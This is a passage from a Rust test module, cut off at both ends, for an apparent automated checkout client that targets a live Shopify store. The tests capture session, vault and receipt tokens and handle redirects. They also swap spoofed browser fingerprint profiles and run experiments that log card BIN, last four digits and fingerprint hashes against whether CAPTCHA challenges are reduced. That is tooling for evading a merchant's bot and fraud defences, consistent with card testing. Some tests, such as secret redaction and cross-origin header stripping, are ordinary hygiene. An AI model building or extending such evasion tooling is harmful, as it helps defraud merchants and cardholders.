            HeaderValue::from_static("header-session-token"),
        );
        from_header.capture_response_headers(&url("https://minky.com/cart"), &headers);
        from_header.capture_checkout_html(
            r#"<script>{"token":"generic-token","checkoutToken":"generic-checkout-token"}</script>"#,
        );
        assert_eq!(from_header.ctx().session_token, "header-session-token");

        let mut explicit = DynamicSession::new_default().expect("client");
        explicit.capture_checkout_html(
            r#"{"token":"generic-later","sessionToken":"explicit-session-token"}"#,
        );
        assert_eq!(explicit.ctx().session_token, "explicit-session-token");

        let mut generic_only = DynamicSession::new_default().expect("client");
        generic_only
            .capture_checkout_html(r#"<script>var checkoutToken = "generic-only-token";</script>"#);
        assert_eq!(generic_only.ctx().session_token, "generic-only-token");

        // Generic vaultDomain branch fills payment_session_scope and PCI
        // /sessions fallback from hostedFieldsUrl host.
        let mut vault = DynamicSession::new_default().expect("client");
        vault.capture_checkout_html(
            r#"{"hostedFieldsUrl":"https://checkout.pci.shopifyinc.com/build/abc1234/hosted_fields.html","vaultDomain":"vault.example.com"}"#,
        );
        assert_eq!(
            vault.captured_fields().vault_domain.as_deref(),
            Some("vault.example.com")
        );
        assert_eq!(vault.ctx().payment_session_scope, "vault.example.com");
        assert_eq!(
            vault.captured_fields().pci_sessions_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/sessions")
        );

        // Currency priority: presentmentCurrency before currencyCode.
        let mut currency = DynamicSession::new_default().expect("client");
        currency.capture_checkout_html(
            r#"{"currencyCode":"USD","presentmentCurrency":"EUR","currency":"GBP"}"#,
        );
        assert_eq!(currency.ctx().currency, "EUR");
    }

    #[test]
    fn proposal_pci_submit_and_poll_json_capture() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        let proposal = json!({
            "data": {
                "proposal": {
                    "sessionToken": "proposal-session-token",
                    "sessionTokenRefresh": "proposal-refresh-token",
                    "queueToken": "proposal-queue-token",
                    "delivery": {
                        "deliveryLines": [{
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyByHandle": {"handle": "delivery-handle-1"}
                            }
                        }]
                    },
                    "deliveryExpectations": {
                        "deliveryExpectationLines": [{"signedHandle": "signed-handle-1"}]
                    },
                    "sellerProposal": {
                        "paymentMethod": {
                            "paymentMethodIdentifier": "payment-method-1"
                        }
                    }
                }
            }
        });
        session.capture_proposal_json(&proposal);
        assert_eq!(session.ctx().session_token, "proposal-session-token");
        assert_eq!(
            session.captured_fields().session_token_refresh.as_deref(),
            Some("proposal-refresh-token")
        );
        assert_eq!(session.ctx().queue_token, "proposal-queue-token");
        assert_eq!(session.ctx().delivery_handle, "delivery-handle-1");
        assert_eq!(session.ctx().signed_handle, "signed-handle-1");
        assert_eq!(session.ctx().payment_method_identifier, "payment-method-1");

        session.capture_pci_sessions_json(&json!({"id": "vault-session-1"}));
        assert_eq!(session.ctx().vault_session_id, "vault-session-1");

        session.capture_submit_json(&json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitSuccess",
                    "receipt": {
                        "__typename": "ProcessingReceipt",
                        "id": "gid://shopify/ProcessedReceipt/receipt-1",
                        "pollDelay": 500
                    }
                }
            }
        }));
        assert_eq!(
            session.ctx().receipt_id,
            "gid://shopify/ProcessedReceipt/receipt-1"
        );
        assert_eq!(
            session.captured_fields().submit_result_type.as_deref(),
            Some("SubmitSuccess")
        );
        assert_eq!(
            session.captured_fields().submit_status.as_deref(),
            Some("SubmitSuccess")
        );
        assert_eq!(
            session.captured_fields().submit_receipt_type.as_deref(),
            Some("ProcessingReceipt")
        );
        assert_eq!(session.captured_fields().receipt_poll_delay_ms, Some(500));

        session.capture_poll_json(&json!({
            "data": {
                "pollForReceipt": {
                    "__typename": "FailedReceipt",
                    "processingError": {
                        "__typename": "PaymentFailed",
                        "code": "CAPTCHA_REQUIRED"
                    },
                    "hasOffsitePaymentMethod": false,
                    "recoveryAction": null
                }
            }
        }));
        assert_eq!(
            session.captured_fields().poll_receipt_type.as_deref(),
            Some("FailedReceipt")
        );
        assert_eq!(
            session.captured_fields().poll_error_type.as_deref(),
            Some("PaymentFailed")
        );
        assert_eq!(
            session.captured_fields().processing_error_code.as_deref(),
            Some("CAPTCHA_REQUIRED")
        );
        assert_eq!(
            session.captured_fields().has_offsite_payment_method,
            Some(false)
        );
        assert!(session.captured_fields().recovery_action.is_null());
        assert!(session.captured_fields().captcha_required);

        session.capture_poll_json(&json!({
            "data": {
                "pollForReceipt": {
                    "__typename": "ProcessedReceipt",
                    "hasOffsitePaymentMethod": false,
                    "recoveryAction": {"type": "NONE"}
                }
            }
        }));
        assert!(!session.captured_fields().captcha_required);
        assert!(session.captured_fields().processing_error_code.is_none());
        assert_eq!(
            session.captured_fields().poll_receipt_type.as_deref(),
            Some("ProcessedReceipt")
        );
        assert!(session.captured_fields().poll_error_type.is_none());
        assert_eq!(
            session.captured_fields().recovery_action["type"],
            json!("NONE")
        );

        // Actual live Minky shape: receipt/error fields nested directly under
        // data.receipt with hasOffsitePaymentMethod/recoveryAction inside
        // processingError, and no top-level pollForReceipt object.
        session.capture_poll_json(&json!({
            "data": {
                "receipt": {
                    "__typename": "FailedReceipt",
                    "processingError": {
                        "code": "CAPTCHA_REQUIRED",
                        "hasOffsitePaymentMethod": false,
                        "recoveryAction": null,
                        "__typename": "PaymentFailed"
                    }
                }
            }
        }));
        assert_eq!(
            session.captured_fields().poll_receipt_type.as_deref(),
            Some("FailedReceipt")
        );
        assert_eq!(
            session.captured_fields().poll_error_type.as_deref(),
            Some("PaymentFailed")
        );
        assert_eq!(
            session.captured_fields().processing_error_code.as_deref(),
            Some("CAPTCHA_REQUIRED")
        );
        assert_eq!(
            session.captured_fields().has_offsite_payment_method,
            Some(false)
        );
        assert!(session.captured_fields().recovery_action.is_null());
        assert!(session.captured_fields().captcha_required);

        // Exact CAPTCHA_REQUIRED match: superstring must not count.
        session.capture_poll_json(&json!({
            "data": {
                "receipt": {
                    "__typename": "FailedReceipt",
                    "processingError": {"code": "NOT_CAPTCHA_REQUIRED"}
                }
            }
        }));
        assert!(!session.captured_fields().captcha_required);
    }

    #[test]
    fn attempt_token_is_dynamic_deterministic_and_overridable() {
        let first = make_attempt_token("chk_123", 42);
        assert_eq!(first, make_attempt_token("chk_123", 42));
        assert_ne!(first, make_attempt_token("chk_123", 43));
        let (prefix, suffix) = first.split_once('-').expect("prefix-suffix");
        assert_eq!(prefix, "chk_123");
        assert_eq!(suffix.len(), ATTEMPT_TOKEN_SUFFIX_LEN);
        assert!(suffix
            .chars()
            .all(|ch| ch.is_ascii_lowercase() || ch.is_ascii_digit()));

        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        session.ctx_mut().checkout_id = "chk_dynamic".to_string();
        let generated = session.generate_attempt_token();
        assert!(generated.starts_with("chk_dynamic-"));
        assert_eq!(session.ctx().attempt_token, generated);
        assert_eq!(
            generated.rsplit_once('-').unwrap().1.len(),
            ATTEMPT_TOKEN_SUFFIX_LEN
        );

        let second = session.refresh_attempt_token();
        assert!(second.starts_with("chk_dynamic-"));
        assert_eq!(session.ctx().attempt_token, second);

        let provided = session.set_attempt_token("caller-provided-token");
        assert_eq!(provided, "caller-provided-token");
        assert_eq!(session.ctx().attempt_token, "caller-provided-token");
    }

    #[test]
    fn dynamic_session_snapshot_and_debug_output_redact_secrets() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        let headers = {
            let mut headers = HeaderMap::new();
            headers.insert(
                "set-cookie",
                HeaderValue::from_static("secretcookie=super-secret-cookie-value; Path=/"),
            );
            headers.insert(
                "x-checkout-one-session-token",
                HeaderValue::from_static("super-secret-session-token"),
            );
            headers.insert(
                "x-checkout-web-build-id",
                HeaderValue::from_static("super-secret-build-id"),
            );
            headers
        };
        session.capture_response_headers(&url("https://minky.com/cart"), &headers);
        session.ctx_mut().checkout_id = "super-secret-checkout-id".to_string();
        session.ctx_mut().attempt_token = "super-secret-attempt-token".to_string();
        session.capture_pci_sessions_json(&json!({"id": "super-secret-vault-id"}));

        let snapshot = session.snapshot();
        assert_eq!(snapshot.session_token, "super-secret-session-token");
        assert_eq!(snapshot.vault_session_id, "super-secret-vault-id");
        assert_eq!(snapshot.cookies.len(), 1);
        assert_eq!(snapshot.cookies[0].name, "secretcookie");

        let rendered = [
            format!("{session:?}"),
            format!("{session}"),
            format!("{snapshot:?}"),
            format!("{snapshot}"),
            format!("{:?}", session.jar()),
            format!("{}", session.jar()),
            format!("{:?}", session.captured_fields()),
            format!("{}", session.captured_fields()),
            format!("{:?}", session.observations()),
            format!("{}", session.redacted_state()),
            format!("{:?}", session.jar().cookies()[0]),
            format!("{}", session.jar().cookies()[0]),
        ];
        for output in rendered {
            for secret in [
                "super-secret-cookie-value",
                "super-secret-session-token",
                "super-secret-build-id",
                "super-secret-checkout-id",
                "super-secret-attempt-token",
                "super-secret-vault-id",
            ] {
                assert!(
                    !output.contains(secret),
                    "rendered state leaked {secret}: {output}"
                );
            }
        }
        let state = session.redacted_state();
        assert_eq!(state.cookie_count, 1);
        assert!(state.has_session_token);
        assert!(state.has_vault_session_id);
        assert!(!format!("{state:?}").contains("super-secret"));
    }

    #[test]
    fn redacted_state_ignores_placeholders_and_flips_after_real_capture() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        let fresh = session.redacted_state();
        assert!(fresh.cookies.is_empty());
        assert_eq!(fresh.cookie_count, 0);
        assert!(!fresh.has_checkout_id);
        assert!(!fresh.has_checkout_token);
        assert!(!fresh.has_session_token);
        assert!(!fresh.has_session_token_refresh);
        assert!(!fresh.has_queue_token);
        assert!(!fresh.has_checkout_build_id);
        assert!(!fresh.has_source_token);
        assert!(!fresh.has_vault_session_id);
        assert!(!fresh.has_receipt_id);
        assert!(!fresh.has_payment_method_identifier);
        assert!(!fresh.has_identification_signature);

        session.capture_checkout_url(&url(
            "https://minky.com/checkouts/cn/real-checkout?_r=real-token&rctx=real-rctx",
        ));
        session.capture_checkout_html(
            r#"{"sessionToken":"real-session","queueToken":"real-queue","commitSha":"real-build-id","sourceToken":"real-source","x-checkout-cardsink-caller-identification-signature":"real-signature"}"#,
        );
        session.capture_proposal_json(&json!({
            "data": {
                "proposal": {
                    "sessionTokenRefresh": "real-refresh",
                    "paymentMethodIdentifier": "real-payment-method"
                }
            }
        }));
        session.capture_pci_sessions_json(&json!({"id": "real-vault-session"}));
        session.capture_submit_json(&json!({
            "data": {
                "submitForCompletion": {
                    "__typename": "SubmitSuccess",
                    "receipt": {"id": "gid://shopify/ProcessedReceipt/real-receipt"}
                }
            }
        }));

        let captured = session.redacted_state();
        assert!(captured.has_checkout_id);
        assert!(captured.has_checkout_token);
        assert!(captured.has_session_token);
        assert!(captured.has_session_token_refresh);
        assert!(captured.has_queue_token);
        assert!(captured.has_checkout_build_id);
        assert!(captured.has_source_token);
        assert!(captured.has_vault_session_id);
        assert!(captured.has_receipt_id);
        assert!(captured.has_payment_method_identifier);
        assert!(captured.has_identification_signature);

        // Live captured values equal to fixture defaults must still report
        // true because has_* tracks actual capture events, not value contents.
        let mut fixture_values = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        headers.insert(
            "x-checkout-web-build-id",
            HeaderValue::from_static("ad7d81682d543a577cb20584107fda4b1e16d02c"),
        );
        headers.insert(
            "x-checkout-one-session-token",
            HeaderValue::from_static("<REDACTED_TOKEN>"),
        );
        fixture_values.capture_response_headers(&url("https://minky.com/cart"), &headers);
        fixture_values.capture_proposal_json(&json!({
            "data": {"proposal": {"paymentMethodIdentifier": "bcfeb4d18c53f3836e15ca1366078dd4"}}
        }));
        fixture_values.capture_submit_json(&json!({
            "data": {
                "submitForCompletion": {
                    "receipt": {
                        "id": "gid://shopify/ProcessedReceipt/53d0c03770db1e6e6a21ff5d3b6cacfd"
                    }
                }
            }
        }));
        let fixture_state = fixture_values.redacted_state();
        assert!(fixture_state.has_checkout_build_id);
        assert!(fixture_state.has_session_token);
        assert!(fixture_state.has_payment_method_identifier);
        assert!(fixture_state.has_receipt_id);
    }

    #[test]
    fn redirect_metadata_debug_and_display_redact_urls_and_locations() {
        let from =
            url("https://minky.com/checkouts/cn/secret-checkout-id?token=secret-query-token");
        let to = url("https://checkout.example/secret-landing?rctx=secret-rctx-token");
        let hop = RedirectHop {
            from_url: from.clone(),
            to_url: to.clone(),
            status: 302,
            location: "https://minky.com/secret-location-token".to_string(),
            set_cookie_count: 1,
        };
        let meta = ResponseMeta {
            url: from.clone(),
            status: 302,
            content_type: Some("text/html".to_string()),
            location: Some("https://minky.com/secret-meta-location".to_string()),
            set_cookie_count: 1,
            captured_session_token: false,
            captured_build_id: false,
        };
        let response = CapturedResponse {
            status: StatusCode::from_u16(302).expect("status"),
            final_url: to,
            headers: HeaderMap::new(),
            body_bytes: b"super-secret-body-token".to_vec(),
            redirects: vec![hop.clone()],
        };
        let summary = HeaderCaptureSummary {
            set_cookie_applied: 1,
            captured_session_token: false,
            captured_build_id: false,
            location: Some("https://minky.com/secret-summary-location".to_string()),
        };
        let rendered = [
            format!("{hop:?}"),
            format!("{hop}"),
            format!("{meta:?}"),
            format!("{meta}"),
            format!("{response:?}"),
            format!("{response}"),
            format!("{summary:?}"),
            format!("{summary}"),
        ];
        for output in rendered {
            for secret in [
                "secret-checkout-id",
                "secret-query-token",
                "secret-landing",
                "secret-rctx-token",
                "secret-location-token",
                "secret-meta-location",
                "secret-summary-location",
                "super-secret-body-token",
            ] {
                assert!(
                    !output.contains(secret),
                    "metadata rendering leaked {secret}: {output}"
                );
            }
        }
    }

    #[derive(Clone)]
    struct MockRequest {
        method: String,
        path: String,
        headers: Vec<(String, String)>,
        body: Vec<u8>,
    }

    impl MockRequest {
        fn header(&self, name: &str) -> Option<&str> {
            self.headers
                .iter()
                .find(|(key, _)| key.eq_ignore_ascii_case(name))
                .map(|(_, value)| value.as_str())
        }
    }

    fn test_http_response(status: &str, headers: &[&str], body: &str) -> String {
        let mut response = format!(
            "HTTP/1.1 {}\r\nContent-Length: {}\r\nConnection: close\r\n",
            status,
            body.len()
        );
        for header in headers {
            response.push_str(header);
            response.push_str("\r\n");
        }
        response.push_str("\r\n");
        response.push_str(body);
        response
    }

    fn read_mock_request(stream: &mut TcpStream) -> Option<MockRequest> {
        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
        let mut buffer = Vec::new();
        let mut chunk = [0u8; 1024];
        let header_end = loop {
            if let Some(position) = buffer.windows(4).position(|window| window == b"\r\n\r\n") {
                break position + 4;
            }
            let read = stream.read(&mut chunk).ok()?;
            if read == 0 {
                return None;
            }
            buffer.extend_from_slice(&chunk[..read]);
        };
        let head = String::from_utf8_lossy(&buffer[..header_end - 4]).to_string();
        let mut lines = head.split("\r\n");
        let request_line = lines.next()?;
        let mut request_parts = request_line.split_whitespace();
        let method = request_parts.next()?.to_string();
        let path = request_parts.next()?.to_string();
        let mut headers = Vec::new();
        for line in lines {
            if let Some((name, value)) = line.split_once(':') {
                headers.push((name.trim().to_ascii_lowercase(), value.trim().to_string()));
            }
        }
        let content_length = headers
            .iter()
            .find(|(name, _)| name == "content-length")
            .and_then(|(_, value)| value.parse::<usize>().ok())
            .unwrap_or(0);
        let mut body = buffer[header_end..].to_vec();
        while body.len() < content_length {
            let read = stream.read(&mut chunk).ok()?;
            if read == 0 {
                break;
            }
            body.extend_from_slice(&chunk[..read]);
        }
        body.truncate(content_length);
        Some(MockRequest {
            method,
            path,
            headers,
            body,
        })
    }

    fn spawn_mock_server<F>(
        expected_requests: usize,
        handler: F,
    ) -> (String, Arc<Mutex<Vec<MockRequest>>>)
    where
        F: Fn(&MockRequest, usize) -> String + Send + 'static,
    {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind mock server");
        let address = listener.local_addr().expect("local addr");
        let requests = Arc::new(Mutex::new(Vec::new()));
        let recorded = Arc::clone(&requests);
        thread::spawn(move || {
            for index in 0..expected_requests {
                let Ok((mut stream, _)) = listener.accept() else {
                    break;
                };
                if let Some(request) = read_mock_request(&mut stream) {
                    recorded.lock().expect("lock").push(request.clone());
                    let response = handler(&request, index);
                    let _ = stream.write_all(response.as_bytes());
                    let _ = stream.flush();
                }
            }
        });
        (format!("http://127.0.0.1:{}", address.port()), requests)
    }

    fn run_async<F: std::future::Future>(future: F) -> F::Output {
        tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .expect("tokio runtime")
            .block_on(future)
    }

    #[test]
    fn dynamic_redirect_follows_302_post_to_get_and_captures_cookies() {
        let (base, requests) = spawn_mock_server(2, |_, index| {
            if index == 0 {
                test_http_response(
                    "302 Found",
                    &["Location: /step2", "Set-Cookie: hop1=one; Path=/"],
                    "",
                )
            } else {
                test_http_response("200 OK", &["Set-Cookie: hop2=two; Path=/"], "final")
            }
        });
        let mut session = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        headers.insert("content-type", HeaderValue::from_static("application/json"));
        headers.insert("content-length", HeaderValue::from_static("7"));
        headers.insert("cookie", HeaderValue::from_static("<REDACTED_COOKIE>"));
        headers.insert(
            "authorization",
            HeaderValue::from_static("Bearer same-origin"),
        );
        headers.insert("origin", HeaderValue::from_static("https://minky.com"));
        headers.insert(
            "referer",
            HeaderValue::from_static("https://minky.com/cart"),
        );
        headers.insert(
            "x-checkout-one-session-token",
            HeaderValue::from_static("same-session"),
        );
        let response = run_async(session.send_with_redirects(
            Method::POST,
            url(&format!("{base}/start")),
            headers,
            Some(b"{\"x\":1}".to_vec()),
        ))
        .expect("redirect flow");
        assert_eq!(response.status, StatusCode::OK);
        assert_eq!(response.text(), "final");
        assert_eq!(response.redirects.len(), 1);
        assert_eq!(response.redirects[0].status, 302);
        assert_eq!(response.redirects[0].from_url.path(), "/start");
        assert_eq!(response.redirects[0].to_url.path(), "/step2");
        assert_eq!(response.redirects[0].set_cookie_count, 1);
        assert_eq!(session.redirect_history().len(), 1);
        assert_eq!(session.observations().len(), 2);

        let recorded = requests.lock().expect("requests");
        assert_eq!(recorded.len(), 2);
        assert_eq!(recorded[0].method, "POST");
        assert_eq!(recorded[0].body, b"{\"x\":1}");
        assert!(recorded[0].header("cookie").is_none());
        assert_eq!(recorded[1].method, "GET");
        assert!(recorded[1].body.is_empty());
        let second_cookie = recorded[1].header("cookie").expect("hop1 cookie");
        assert!(second_cookie.contains("hop1=one"));
        assert_eq!(
            recorded[1].header("authorization"),
            Some("Bearer same-origin")
        );
        assert_eq!(
            recorded[1].header("x-checkout-one-session-token"),
            Some("same-session")
        );
        assert_eq!(recorded[1].header("origin"), Some("https://minky.com"));
        assert_eq!(
            recorded[1].header("referer"),
            Some("https://minky.com/cart")
        );
        assert!(recorded[1].header("content-type").is_none());
        assert!(recorded[1].header("content-length").is_none());
        drop(recorded);
        let cookie = session
            .jar()
            .cookie_header_for(&url(&format!("{base}/step2")))
            .expect("jar cookies");
        assert!(cookie.contains("hop1=one"));
        assert!(cookie.contains("hop2=two"));
    }

    #[test]
    fn dynamic_redirect_307_preserves_method_and_body() {
        let (base, requests) = spawn_mock_server(2, |_, index| {
            if index == 0 {
                test_http_response("307 Temporary Redirect", &["Location: /dest"], "")
            } else {
                test_http_response("200 OK", &[], "done")
            }
        });
        let mut session = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        headers.insert("content-type", HeaderValue::from_static("text/plain"));
        let response = run_async(session.send_with_redirects(
            Method::POST,
            url(&format!("{base}/start")),
            headers,
            Some(b"payload".to_vec()),
        ))
        .expect("307 flow");
        assert_eq!(response.text(), "done");
        let recorded = requests.lock().expect("requests");
        assert_eq!(recorded.len(), 2);
        assert_eq!(recorded[0].method, "POST");
        assert_eq!(recorded[1].method, "POST");
        assert_eq!(recorded[1].path, "/dest");
        assert_eq!(recorded[1].body, b"payload");
        assert_eq!(recorded[1].header("content-type"), Some("text/plain"));
    }

    #[test]
    fn dynamic_redirect_errors_on_missing_or_invalid_location() {
        let (base, _) = spawn_mock_server(2, |request, _| {
            if request.path == "/missing" {
                test_http_response("302 Found", &[], "")
            } else {
                test_http_response("302 Found", &["Location: http://[::1"], "")
            }
        });
        let mut session = DynamicSession::new_default().expect("client");
        let missing = run_async(session.send_with_redirects(
            Method::GET,
            url(&format!("{base}/missing")),
            HeaderMap::new(),
            None,
        ))
        .expect_err("missing location must error");
        assert!(missing.to_string().contains("missing a Location"));
        let invalid = run_async(session.send_with_redirects(
            Method::GET,
            url(&format!("{base}/invalid")),
            HeaderMap::new(),
            None,
        ))
        .expect_err("invalid location must error");
        assert!(invalid.to_string().contains("invalid redirect Location"));
        assert!(session.redirect_history().is_empty());
    }

    #[test]
    fn dynamic_redirect_errors_when_max_redirects_exceeded() {
        let (base, requests) = spawn_mock_server(MAX_REDIRECTS + 1, |_, _| {
            test_http_response("302 Found", &["Location: /loop"], "")
        });
        let mut session = DynamicSession::new_default().expect("client");
        let error = run_async(session.send_with_redirects(
            Method::GET,
            url(&format!("{base}/loop")),
            HeaderMap::new(),
            None,
        ))
        .expect_err("max redirects must error");
        assert!(error.to_string().contains("too many redirects"));
        assert_eq!(session.redirect_history().len(), MAX_REDIRECTS);
        assert_eq!(requests.lock().expect("requests").len(), MAX_REDIRECTS + 1);
    }

    #[test]
    fn dynamic_redirect_strips_sensitive_headers_cross_origin() {
        let (target_base, target_requests) =
            spawn_mock_server(1, |_, _| test_http_response("200 OK", &[], "landing"));
        let target_landing = format!("{target_base}/landing");
        let (source_base, source_requests) = spawn_mock_server(1, move |_, _| {
            format!(
                "HTTP/1.1 302 Found\r\nLocation: {}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                target_landing
            )
        });
        let mut session = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        for (name, value) in [
            ("authorization", "Bearer secret"),
            ("proxy-authorization", "Basic secret"),
            ("x-checkout-one-session-token", "secret-session"),
            ("shopify-identification-signature", "secret-signature"),
            (
                "x-checkout-cardsink-caller-identification-signature",
                "secret-cardsink",
            ),
            ("x-checkout-web-source-id", "secret-source"),
            ("shopify-checkout-source", "id=secret, type=cn"),
            ("origin", "http://127.0.0.1:1234"),
            ("referer", "http://127.0.0.1:1234/cart"),
            ("cookie", "caller=secret-cookie"),
            ("x-custom", "keep-me"),
        ] {
            headers.insert(name, HeaderValue::from_static(value));
        }
        let response = run_async(session.send_with_redirects(
            Method::GET,
            url(&format!("{source_base}/start")),
            headers,
            None,
        ))
        .expect("cross-origin redirect");
        assert_eq!(response.status, StatusCode::OK);
        assert_eq!(response.text(), "landing");
        let source_recorded = source_requests.lock().expect("source requests");
        assert_eq!(source_recorded.len(), 1);
        assert_eq!(
            source_recorded[0].header("authorization"),
            Some("Bearer secret")
        );
        assert_eq!(
            source_recorded[0].header("cookie"),
            Some("caller=secret-cookie")
        );
        drop(source_recorded);

        let target_recorded = target_requests.lock().expect("target requests");
        assert_eq!(target_recorded.len(), 1);
        for name in [
            "authorization",
            "proxy-authorization",
            "x-checkout-one-session-token",
            "shopify-identification-signature",
            "x-checkout-cardsink-caller-identification-signature",
            "x-checkout-web-source-id",
            "shopify-checkout-source",
            "origin",
            "referer",
            "cookie",
        ] {
            assert!(
                target_recorded[0].header(name).is_none(),
                "cross-origin header leaked: {name}"
            );
        }
        assert_eq!(target_recorded[0].header("x-custom"), Some("keep-me"));
    }

    fn temp_log_path(tag: &str) -> std::path::PathBuf {
        static NEXT: AtomicU64 = AtomicU64::new(0);
        let counter = NEXT.fetch_add(1, Ordering::Relaxed);
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|duration| duration.as_nanos())
            .unwrap_or(0);
        std::env::temp_dir().join(format!(
            "rust_sh_exp_test_{}_{}_{}.jsonl",
            tag,
            std::process::id(),
            nanos ^ counter as u128
        ))
    }

    fn sample_run(
        variant_id: &str,
        conditions: &[&str],
        outcome: RunOutcome,
        captcha_required: bool,
        step_completion_ratio: f64,
    ) -> ExperimentRun {
        let steps_completed = vec!["cart_add".to_string()];
        let captcha_observed =
            captcha_required || ExperimentRun::derive_captcha_observed(outcome, &steps_completed);
        ExperimentRun {
            run_id: format!("run-{}-{}", variant_id, current_utc_timestamp()),
            timestamp: current_utc_timestamp(),
            variant_id: variant_id.to_string(),
            active_conditions: conditions.iter().map(|item| item.to_string()).collect(),
            profile_id: DeviceProfile::baseline().id,
            card_bin: "000000".to_string(),
            card_last4: "0000".to_string(),
            card_fingerprint_hash: "0000000000000000".to_string(),
            card_exp_month: "12".to_string(),
            card_exp_year: "30".to_string(),
            site: "https://minky.com".to_string(),
            outcome,
            captcha_observed,
            captcha_required,
            captcha_reduced: None,
            proxy_outcome: None,
            requests_made: 1,
            steps_completed,
            step_completion_ratio,
            success_ratio: outcome.success_value(),
            risk_flags: Vec::new(),
            notes: String::new(),
        }
    }

    #[test]
    fn device_profiles_are_coherent_and_baseline_preserves_observed_headers() {
        let baseline = DeviceProfile::baseline();
        assert!(baseline.validate().is_ok());
        for profile in DeviceProfile::builtin_profiles() {
            assert!(
                profile.validate().is_ok(),
                "builtin profile {} incoherent: {:?}",
                profile.id,
                profile.coherence_errors()
            );
        }

        let ctx = FlowContext::default();
        let checkout = checkout_document_headers(&ctx, true).expect("checkout headers");
        assert_eq!(
            header_value(&checkout, "user-agent"),
            Some(OBSERVED_USER_AGENT)
        );
        assert_eq!(header_value(&checkout, "accept-language"), Some("en-GB"));
        assert_eq!(header_value(&checkout, "sec-ch-ua"), Some(OBSERVED_CH_UA));
        assert_eq!(header_value(&checkout, "sec-ch-ua-mobile"), Some("?0"));
        assert_eq!(
            header_value(&checkout, "sec-ch-ua-platform"),
            Some("\"Windows\"")
        );

        let (_, cart_headers, _) = cart_add_request_parts(&ctx).expect("cart headers");
        assert_eq!(
            header_value(&cart_headers, "user-agent"),
            Some(OBSERVED_USER_AGENT)
        );
        assert_eq!(
            header_value(&cart_headers, "accept-language"),
            Some("en-US,en;q=0.9")
        );
        assert_eq!(
            header_value(&cart_headers, "sec-ch-ua-platform"),
            Some("\"Windows\"")
        );

        let (_, hcaptcha_headers) = hcaptcha_api_request_parts(&ctx).expect("hcaptcha headers");
        assert_eq!(
            header_value(&hcaptcha_headers, "user-agent"),
            Some(OBSERVED_USER_AGENT)
        );
        assert_eq!(
            header_value(&hcaptcha_headers, "accept-language"),
            Some("en-US,en;q=0.9")
        );
        assert!(hcaptcha_headers.get("sec-ch-ua").is_none());

        // Impossible combination: Safari UA + sec-ch-ua hints.
        let mut impossible = DeviceProfile::baseline();
        impossible.browser_family = BrowserFamily::Safari;
        impossible.browser_version = "18.2".to_string();
        impossible.os_platform = "macOS".to_string();
        impossible.user_agent = DeviceProfile::safari_macos_18().user_agent;
        assert!(impossible.validate().is_err());
        assert!(impossible
            .coherence_errors()
            .iter()
            .any(|error| error.contains("sec-ch-ua")));
        let mut rejected_ctx = FlowContext::default();
        assert!(rejected_ctx.apply_device_profile(impossible).is_err());
        assert_eq!(rejected_ctx.device_profile.id, DeviceProfile::baseline().id);

        // Coherent profile swap updates all dependent headers and removes CH
        // for Firefox; still counts as one logical variant condition.
        let firefox = DeviceProfile::firefox_windows_135();
        let mut session =
            DynamicSession::new_with_device_profile(FlowContext::default(), firefox.clone())
                .expect("session");
        let headers = checkout_document_headers(session.ctx(), true).expect("headers");
        assert_eq!(
            header_value(&headers, "user-agent"),
            Some(firefox.user_agent.as_str())
        );
        assert_eq!(
            header_value(&headers, "accept-language"),
            Some(firefox.checkout_accept_language.as_str())
        );
        assert!(headers.get("sec-ch-ua").is_none());
        assert!(headers.get("sec-ch-ua-mobile").is_none());
        assert!(headers.get("sec-ch-ua-platform").is_none());

        session
            .apply_device_profile(DeviceProfile::chrome_windows_v158())
            .expect("apply profile");
        assert_eq!(session.device_profile().id, "chrome_158_windows");
        let (_, headers_v158, _) = cart_add_request_parts(session.ctx()).expect("cart headers");
        assert!(header_value(&headers_v158, "user-agent")
            .unwrap()
            .contains("Chrome/158.0.0.0"));
        assert!(header_value(&headers_v158, "sec-ch-ua")
            .unwrap()
            .contains("v=\"158\""));

        let profile_variant = ExperimentVariant::with_profile(
            "safari_profile",
            "swap coherent device profile",
            DeviceProfile::safari_macos_18(),
        );
        assert_eq!(profile_variant.active_condition_keys().len(), 1);
        assert_eq!(profile_variant.condition_count(), 1);
    }

    #[test]
    fn payload_options_preserve_baseline_and_apply_single_field_variations() {
        let baseline_ctx = FlowContext::default();
        let proposal = proposal_request_body(&baseline_ctx, ProposalStage::Address);
        assert_eq!(
            proposal["variables"]["includeApproximatePostalCode"],
            json!(false)
        );
        assert!(proposal["variables"]["payment"]
            .get("creditCardBin")
            .is_none());
        let shipping_proposal =
            proposal_request_body(&baseline_ctx, ProposalStage::ShippingConfirm);
        assert_eq!(
            shipping_proposal["variables"]["payment"]["creditCardBin"],
            json!(baseline_ctx.card_bin)
        );
        assert_eq!(
            proposal["variables"]["buyerIdentity"]["marketingConsent"][0]["email"]["consentState"],
            json!("DECLINED")
        );
        assert_eq!(
            proposal["variables"]["note"]["customAttributes"][0]["value"],
            json!(baseline_ctx.fingerprint_id)
        );
        let buyer_proposal = proposal_request_body(&baseline_ctx, ProposalStage::BuyerIdentity);
        assert_eq!(
            buyer_proposal["variables"]["buyerIdentity"]["marketingConsent"][0]["email"]
                ["consentState"],
            json!("PARTIALLY_GRANTED")
        );
        let initial_proposal = proposal_request_body(&baseline_ctx, ProposalStage::Initial);
        assert_eq!(
            initial_proposal["variables"]["buyerIdentity"]["marketingConsent"],
            json!([])
        );

        let submit = submit_request_body(&baseline_ctx);
        assert_eq!(
            submit["variables"]["includeApproximatePostalCode"],
            json!(false)
        );
        assert_eq!(
            submit["variables"]["input"]["payment"]["creditCardBin"],
            json!(baseline_ctx.card_bin)
        );
        assert_eq!(
